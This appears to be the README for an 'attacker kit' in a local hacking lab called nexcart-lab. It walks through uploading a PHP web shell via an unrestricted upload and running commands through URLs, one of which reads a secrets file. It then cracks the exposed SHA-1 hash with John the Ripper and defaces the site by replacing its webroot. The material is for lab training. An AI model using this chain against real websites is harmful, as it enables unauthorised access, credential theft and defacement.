# Attacker kit

Two things live here. Both are only meant to be pointed at your own
`nexcart-lab` container. See the top-level `README.md` for the full
step-by-step walkthrough — this file is just a quick reference for
these two pieces in isolation.

## `webshell.php`

A two-line PoC for the admin panel's unrestricted file upload. Upload
it through **NexCart Admin → Media Upload**, then hit it directly:

```
http://localhost:8080/admin/uploads/webshell.php?cmd=whoami
http://localhost:8080/admin/uploads/webshell.php?cmd=id
http://localhost:8080/admin/uploads/webshell.php?cmd=cat+/var/www/secret/.hidden_admin_notice
```

That last command is the one that matters: it prints the hidden
console's URL, its username, and a SHA-1 hash of its password.

## `wordlist-small.txt`

A tiny bundled wordlist so John the Ripper cracks the hash from
`.hidden_admin_notice` in well under a second, with or without
`rockyou.txt` on your BlackArch box:

```bash
echo 'cbfdac6008f9cab4083784cbd1874f76618d2a97' > hash.txt
john --format=Raw-SHA1 --wordlist=wordlist-small.txt hash.txt
john --show --format=Raw-SHA1 hash.txt
```

(`rockyou.txt` also contains this password, if you'd rather use the
wordlist that ships with BlackArch at `/usr/share/wordlists/rockyou.txt`.)

## `compromised-site.zip`

The "this site has been compromised" page. Upload this exact zip
through the hidden console's **Update Website** feature once you're
logged in there. It replaces the entire live webroot with the contents
of the archive.
